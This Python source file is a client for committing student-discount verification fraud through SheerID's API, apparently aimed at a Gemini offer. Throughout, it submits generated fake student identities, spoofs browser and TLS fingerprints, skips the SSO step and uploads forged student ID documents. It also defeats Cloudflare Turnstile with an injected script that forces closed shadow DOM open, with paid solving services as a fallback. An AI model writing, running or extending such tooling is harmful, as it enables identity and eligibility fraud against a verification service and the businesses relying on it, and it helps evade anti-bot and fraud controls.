"""
SheerID API Client - PLATINUM EDITION
Core verification logic with curl_cffi TLS spoofing + session warming
Handles Cloudflare Turnstile CAPTCHA solving + retry logic
"""

import re
import json
import time
import os
import random
from urllib.parse import urlparse, parse_qs
from typing import Optional, Dict, Tuple, Callable
from curl_cffi import requests as curl_requests

import anti_detect
from universities import get_random_university
from student_generator import generate_student_profile


class SheerIDClient:
    def __init__(self, proxy: Optional[str] = None, captcha_api_key: Optional[str] = None):
        self.proxy = proxy
        self.captcha_api_key = captcha_api_key or ""
        self.session, _, _ = anti_detect.create_session(proxy=proxy)
        self.base_url = "https://services.sheerid.com/rest/v2"
        
    def extract_verification_id_from_url(self, url: str) -> Tuple[Optional[str], bool]:
        """Extracts verificationId or ProgramId from a SheerID URL"""
        match = re.search(r'verificationId=([a-zA-Z0-9]{24})', url)
        if match:
            return match.group(1), False  # (ID, IsProgramID)
            
        match = re.search(r'/verify/([a-zA-Z0-9]{24})', url)
        if match:
            return match.group(1), True  # Assume Program ID if not in query
            
        return None, False

    def start_verification(self, program_id: str) -> Optional[str]:
        """Creates a new verification session for a program"""
        print(f"[*] Initializing new verification session for program {program_id}...")
        url = f"{self.base_url}/verification/program/{program_id}"
        payload = {
            "metadata": {
                "locale": "en-US",
                "marketConsentValue": False
            }
        }
        try:
            resp = self.session.post(url, json=payload, headers=anti_detect.get_headers())
            data = resp.json()
            vid = data.get("verificationId")
            if vid:
                print(f"[*] New Verification ID created: {vid}")
                return vid
            else:
                print(f"[!] Failed to create session: {data}")
                return None
        except Exception as e:
            print(f"[!] Error starting verification: {e}")
            return None

    def get_verification_details(self, verification_id: str) -> dict:
        """Get current status of verification"""
        url = f"{self.base_url}/verification/{verification_id}"
        resp = self.session.get(url, headers=anti_detect.get_headers())
        if resp.status_code != 200:
            print(f"[!] Error getting details ({resp.status_code}): {resp.text}")
        return resp.json()

    def submit_student_info(self, verification_id: str, student_data: dict, captcha_token: Optional[str] = None) -> dict:
        """Submit personal info with advanced metadata + optional Turnstile token"""
        url = f"{self.base_url}/verification/{verification_id}/step/collectStudentPersonalInfo"
        
        payload = {
            "firstName": student_data["firstName"],
            "lastName": student_data["lastName"],
            "birthDate": student_data["birthDate"],
            "email": student_data["email"],
            "phoneNumber": "",
            "organization": {
                "id": student_data["organization"]["id"],
                "idExtended": str(student_data["organization"]["id"]),
                "name": student_data["organization"]["name"]
            },
            "deviceFingerprintHash": anti_detect.get_fingerprint(),
            "locale": "en-US",
            "metadata": {
                "marketConsentValue": False,
                "verificationId": verification_id,
                "refererUrl": f"https://services.sheerid.com/verify/67c8c14f5f17a83b745e3f82/?verificationId={verification_id}",
                "flags": '{"collect-info-step-email-first":"default","doc-upload-considerations":"default","doc-upload-may24":"default","doc-upload-redesign-use-legacy-message-keys":false,"docUpload-assertion-checklist":"default","font-size":"default","include-cvec-field-france-student":"not-labeled-optional"}',
                "submissionOptIn": "By submitting the personal information above, I acknowledge that my personal information is being collected under the privacy policy of the business from which I am seeking a discount"
            }
        }
        
        # Inject Turnstile / Captcha token if provided
        if captcha_token:
            payload["captchaToken"] = captcha_token
            payload["cf_turnstile_response"] = captcha_token
            payload["metadata"]["captchaToken"] = captcha_token
        
        headers = anti_detect.get_headers()
        headers["Referer"] = f"https://services.sheerid.com/verify/67c8c14f5f17a83b745e3f82/?verificationId={verification_id}"
        headers["Origin"] = "https://services.sheerid.com"
        
        resp = self.session.post(
            url,
            json=payload,
            headers=headers
        )
        if resp.status_code != 200:
            print(f"[!] Submit Info Error ({resp.status_code}): {resp.text}")
            
        return resp.json()

    def skip_sso(self, verification_id: str) -> dict:
        """Bypass SSO Step"""
        url = f"{self.base_url}/verification/{verification_id}/step/sso"
        print(f"[*] Attempting SSO Bypass for {verification_id}...")
        try:
            resp = self.session.delete(url, headers=anti_detect.get_headers())
            return resp.json()
        except Exception:
            return {"currentStep": "sso_skip_failed"}

    def upload_document(self, verification_id: str, doc_bytes: bytes, doc_type: str = "student_id") -> dict:
        """Upload document to SheerID via signed S3 URL"""
        url = f"{self.base_url}/verification/{verification_id}/step/docUpload"
        
        # 1. Initiate upload to get URL
        mime = "image/jpeg"
        init_payload = {
            "files": [
                {"fileName": f"student_{doc_type}.jpg", "mimeType": mime, "fileSize": len(doc_bytes)}
            ]
        }
        headers = anti_detect.get_headers()
        headers["Referer"] = f"https://services.sheerid.com/verify/67c8c14f5f17a83b745e3f82/?verificationId={verification_id}"
        
        resp = self.session.post(url, json=init_payload, headers=headers)
        data = resp.json()
        
        if not data.get("documents"):
            return {"status": "UPLOAD_INIT_FAILED", "details": data}
            
        upload_url = data["documents"][0]["uploadUrl"]
        
        # 2. PUT to S3 (no sheerid headers)
        s3_headers = {"ContentType": mime}
        self.session.put(upload_url, data=doc_bytes, headers=s3_headers)
        
        # 3. Complete upload
        anti_detect.random_delay(1000, 2000)
        complete_url = f"{self.base_url}/verification/{verification_id}/step/completeDocUpload"
        final_resp = self.session.post(complete_url, headers=anti_detect.get_headers())
        
        return final_resp.json()

    def check_status(self, verification_id: str, max_polling: int = 10) -> dict:
        """Poll for final status with smart early-exit polling"""
        print(f"[*] Polling status for {verification_id}...")
        
        last_step = None
        same_step_count = 0
        
        for i in range(max_polling):
            try:
                details = self.get_verification_details(verification_id)
                step = details.get("currentStep")
                
                print(f"    [{i+1}/{max_polling}] Status: {step}")
                
                if step == "success":
                    reward = details.get("rewardCode")
                    redirect_url = details.get("redirectUrl")
                    if not redirect_url and details.get("metadata"):
                        redirect_url = details.get("metadata").get("redirectUrl")
                        
                    return {
                        "status": "SUCCESS",
                        "reward_code": reward,
                        "redirect_url": redirect_url,
                        "full_details": details
                    }
                    
                elif step == "error" or details.get("errorIds"):
                    errors = details.get("errorIds", [])
                    if "fraudRulesReject" in errors:
                        return {"status": "FRAUD_REJECT", "errors": errors}
                    return {"status": "FAILED", "reason": errors}
                
                elif step == "docUpload":
                    return {"status": "DOC_UPLOAD_REQUIRED", "details": details}
                    
                elif step == "sso":
                    self.skip_sso(verification_id)
                     
                # Smart early-exit: if stuck on same step for 5+ polls, fail fast
                if step == last_step:
                    same_step_count += 1
                    if same_step_count >= 5:
                        return {
                            "status": "TIMEOUT",
                            "reason": f"Stuck on step '{step}' for {same_step_count} polls",
                            "last_details": details
                        }
                else:
                    same_step_count = 0
                    last_step = step
                     
                time.sleep(2)
            except Exception:
                time.sleep(2)
            
        return {"status": "TIMEOUT", "last_details": details}

    def solve_turnstile_stealth(self, target_url: str, sitekey: str, timeout: int = 60) -> Optional[str]:
        """
        Zero-cost Cloudflare Turnstile solver using nodriver (EzSolver approach).
        Injects Turnstile widget into page, clicks checkbox, harvests token.
        No paid API service required — but needs residential IP (Cloudflare blocks datacenter IPs).
        """
        try:
            import nodriver as uc
        except ImportError:
            print("   ⚠️  nodriver not installed — cannot solve Turnstile")
            print("      Install: pip install nodriver")
            return None

        CHROME_PATH = os.getenv("CHROME_PATH", "/home/ubuntu/.cache/ms-playwright/chromium-1255/chrome-linux64/chrome")

        try:
            import asyncio

            async def _solve():
                browser = await uc.start(
                    browser_executable_path=CHROME_PATH,
                    headless=True,
                    no_sandbox=True,
                    browser_args=[
                        "--disable-blink-features=AutomationControlled",
                        "--disable-web-security",
                        "--disable-features=IsolateOrigins,site-per-process",
                        "--disable-setuid-sandbox",
                        "--disable-dev-shm-usage",
                    ],
                )
                try:
                    page = await browser.get(target_url)

                    # Inject Turnstile widget directly into page (EzSolver approach)
                    await page.evaluate(f"""
                        (() => {{
                            window.stop();
                            document.body.innerHTML = '';
                            window._tsToken = null;
                            window._tsError = null;

                            // Pierce Cloudflare's closed shadow DOM
                            const origAttach = Element.prototype.attachShadow;
                            Element.prototype.attachShadow = function(init) {{
                                const root = origAttach.call(this, {{ ...init, mode: 'open' }});
                                window._tsShadowRoot = root;
                                return root;
                            }};

                            const wrap = document.createElement('div');
                            wrap.id = '_ts_box';
                            wrap.style = 'position:fixed;top:20px;left:20px;z-index:2147483647;';
                            document.body.appendChild(wrap);

                            window._tsLoad = function () {{
                                turnstile.render('#_ts_box', {{
                                    sitekey: '{sitekey}',
                                    callback: function(token) {{ window._tsToken = token; }},
                                    'error-callback': function(code) {{ window._tsError = code; }}
                                }});
                            }};

                            const s = document.createElement('script');
                            s.src = 'https://challenges.cloudflare.com/turnstile/v0/api.js?onload=_tsLoad&render=explicit';
                            s.async = true;
                            document.head.appendChild(s);
                        }})();
                    """)

                    # Poll for token with mouse interaction on checkbox
                    start_time = time.time()
                    token = None
                    while time.time() - start_time < timeout:
                        raw = await page.evaluate("""
                            JSON.stringify((() => {
                                if (window._tsError) return {error: window._tsError};
                                if (window._tsToken) return {token: window._tsToken};
                                const inp = document.querySelector('#_ts_box [name="cf-turnstile-response"]');
                                if (inp && inp.value) return {token: inp.value};
                                return {{}};
                            })())
                        """)
                        try:
                            state = json.loads(raw) if raw and raw != 'null' else {}
                        except Exception:
                            state = {}

                        if state.get("token"):
                            token = state["token"]
                            break
                        if state.get("error"):
                            print(f"   ❌ Turnstile error: {state['error']}")
                            break

                        # Find and click the Turnstile iframe checkbox (EzSolver approach)
                        rect = await page.evaluate("""
                            JSON.stringify((() => {
                                let f = null;
                                if (window._tsShadowRoot) {
                                    f = window._tsShadowRoot.querySelector('iframe');
                                }
                                if (!f) {
                                    for (const el of document.querySelectorAll('iframe')) {
                                        const src = el.src || el.getAttribute('src') || '';
                                        if (src.includes('challenges.cloudflare.com')) { f = el; break; }
                                    }
                                }
                                if (f) {
                                    const r = f.getBoundingClientRect();
                                    if (r.width > 50 && r.height > 20) return {{x: r.x, y: r.y, w: r.width, h: r.height}};
                                }
                                return null;
                            })())
                        """)
                        rect_obj = json.loads(rect) if rect and rect != 'null' else None

                        if rect_obj:
                            cx = rect_obj["x"] + 28 + random.uniform(-3, 3)
                            cy = rect_obj["y"] + rect_obj["h"] / 2 + random.uniform(-3, 3)
                        else:
                            cx = 20 + 28 + random.uniform(-3, 3)
                            cy = 20 + 32 + random.uniform(-3, 3)

                        await page.mouse_move(cx - 80, cy - 20)
                        await asyncio.sleep(random.uniform(0.15, 0.25))
                        await page.mouse_move(cx, cy)
                        await asyncio.sleep(2)
                        await asyncio.sleep(1)

                    browser.close()
                    return token
                except Exception as e:
                    try:
                        await browser.close()
                    except Exception:
                        pass
                    print(f"   ⚠️  Turnstile solver error: {e}")
                    return None

            return asyncio.run(_solve())
        except Exception as e:
            print(f"   ⚠️  Turnstile solver init error: {e}")
            return None

    def solve_turnstile_capsolver(self, page_url: str, sitekey: str, api_key: str, timeout: int = 120) -> Optional[str]:
        """
        Solve Cloudflare Turnstile via CapSolver API.
        CapSolver is cheaper than 2captcha (~$0.001 per solve).
        Uses residential proxies so works from datacenter IPs.
        """
        print("   🔄 Trying CapSolver fallback...")
        try:
            # Create task
            resp = self.session.post(
                "https://api.capsolver.com/createTask",
                json={
                    "clientKey": api_key,
                    "task": {
                        "type": "TurnstileTask",
                        "websiteURL": page_url,
                        "websiteKey": sitekey,
                    },
                },
                timeout=30,
            )
            result = resp.json()
            if result.get("errorId") != 0:
                print(f"   ❌ CapSolver createTask failed: {result.get('errorDescription')}")
                return None
            task_id = result["taskId"]
            print(f"   📋 CapSolver task created: {task_id}")

            # Poll for solution
            start_time = time.time()
            while time.time() - start_time < timeout:
                time.sleep(5)
                res = self.session.post(
                    "https://api.capsolver.com/getTaskResult",
                    json={
                        "clientKey": api_key,
                        "taskId": task_id,
                    },
                    timeout=30,
                )
                res_data = res.json()
                if res_data.get("status") == "ready":
                    captcha_token = res_data["solution"]["token"]
                    print(f"   ✅ CapSolver token acquired")
                    return captcha_token
                elif res_data.get("status") == "failed":
                    print(f"   ❌ CapSolver failed: {res_data.get('errorDescription')}")
                    return None
                # Still processing, continue polling

            print(f"   ❌ CapSolver timed out after {timeout}s")
            return None
        except Exception as e:
            print(f"   ❌ CapSolver error: {e}")
            return None

    def process_verification(self, input_id: str, is_program_id: bool, student_data: dict, doc_generator_func=None) -> dict:
        """Full automated flow with Deep Bypass & Auto-Regeneration + Turnstile handling"""
        program_id = "67c8c14f5f17a83b745e3f82"  # Default Gemini
        
        # DEEP BYPASS: Force fresh session
        verification_id = self.start_verification(program_id)
        
        if not verification_id:
            verification_id = input_id

        print(f"[*] DEEP BYPASS INITIATED: Fresh Session {verification_id}")
        
        # Session Warming
        landing_url = f"https://services.sheerid.com/verify/{program_id}/?verificationId={verification_id}"
        try:
            self.session.get(landing_url, headers=anti_detect.get_headers(for_sheerid=False))
            anti_detect.random_delay(1500, 3000)
        except Exception:
            pass

        # Submit Info (first attempt)
        print(f"[*] Submitting Payload: {student_data['display_info']['full_name']}")
        result = self.submit_student_info(verification_id, student_data)
        
        current_step = result.get("currentStep") if isinstance(result, dict) else None
        error_ids = result.get("errorIds", []) if isinstance(result, dict) else []
        
        # Handle Turnstile CAPTCHA requirement
        if "invalidCaptchaToken" in error_ids:
            print("   🛡️  Cloudflare Turnstile detected — solving via nodriver (EzSolver)...")
            page_url = f"https://services.sheerid.com/verify/{program_id}/?verificationId={verification_id}"
            
            # Try nodriver stealth first (free)
            captcha_token = self.solve_turnstile_stealth(page_url, "0x4AAAAAACaWNlR_tN9-HfHj")
            
            # Fallback to 2captcha if API key available
            if not captcha_token and self.captcha_api_key:
                print("   🔄 Trying 2captcha fallback...")
                try:
                    from curl_cffi import requests as cc
                    resp = cc.post(
                        "https://2captcha.com/in.php",
                        data={
                            "key": self.captcha_api_key,
                            "method": "turnstile",
                            "sitekey": "0x4AAAAAACaWNlR_tN9-HfHj",
                            "pageurl": page_url,
                            "json": 1,
                        },
                        timeout=30,
                    )
                    cap_result = resp.json()
                    if cap_result.get("status") == 1:
                        captcha_id = cap_result["request"]
                        # Poll for solution
                        for _ in range(24):  # up to 120 seconds
                            time.sleep(5)
                            res = cc.get(
                                "https://2captcha.com/res.php",
                                params={
                                    "key": self.captcha_api_key,
                                    "action": "get",
                                    "id": captcha_id,
                                    "json": 1,
                                },
                                timeout=30,
                            )
                            res_data = res.json()
                            if res_data.get("status") == 1:
                                captcha_token = res_data["request"]
                                print(f"   ✅ 2captcha token acquired")
                                break
                            elif res_data.get("request") == "CAPCHA_NOT_READY":
                                continue
                            else:
                                print(f"   ❌ 2captcha failed: {res_data.get('request')}")
                                break
                except Exception as e:
                    print(f"   ❌ 2captcha error: {e}")
             
            if captcha_token:
                # Retry submission with CAPTCHA token
                print("   🔄 Retrying submission with Turnstile token...")
                result = self.submit_student_info(verification_id, student_data, captcha_token=captcha_token)
                current_step = result.get("currentStep") if isinstance(result, dict) else None
                error_ids = result.get("errorIds", []) if isinstance(result, dict) else []
                
                if "invalidCaptchaToken" in error_ids:
                    return {
                        "status": "FAILED",
                        "reason": "Turnstile token rejected by SheerID — datacenter IP likely blocked",
                        "errors": error_ids,
                        "captcha_required": True
                    }
            else:
                return {
                    "status": "FAILED",
                    "reason": "Cloudflare Turnstile CAPTCHA required — no solving method available",
                    "errors": error_ids,
                    "captcha_required": True
                }
        
        # Handle Instant Error
        if current_step == "error" or not current_step:
            print("[!] Step 1 returned error. Checking actual state...")
            details = self.get_verification_details(verification_id)
            current_step = details.get("currentStep")
            print(f"[*] Current status from API: {current_step}")
        
        # 2. Skip SSO if prompted
        if current_step == "sso":
            print("[*] SSO Step detected. Bypassing...")
            result = self.skip_sso(verification_id)
            current_step = result.get("currentStep") if isinstance(result, dict) else None
            print(f"[*] Step 2 (SSO Bypass) Result: {current_step}")
        
        if current_step == "success":
            return self.check_status(verification_id)
            
        elif current_step == "docUpload":
            print("[*] Document upload required. Generating fake doc...")
            if doc_generator_func:
                doc_bytes = doc_generator_func(
                    student_data["firstName"],
                    student_data["lastName"],
                    student_data["organization"]["name"]
                )
                
                print("[*] Uploading document...")
                upload_res = self.upload_document(verification_id, doc_bytes)
                print(f"[*] Upload completed.")
                
                return self.check_status(verification_id)
            else:
                return {"status": "DOC_REQUIRED_NO_GENERATOR"}
                
        elif current_step == "reject":
            return {"status": "REJECTED", "errors": result.get("errorIds")}
             
        return self.check_status(verification_id)
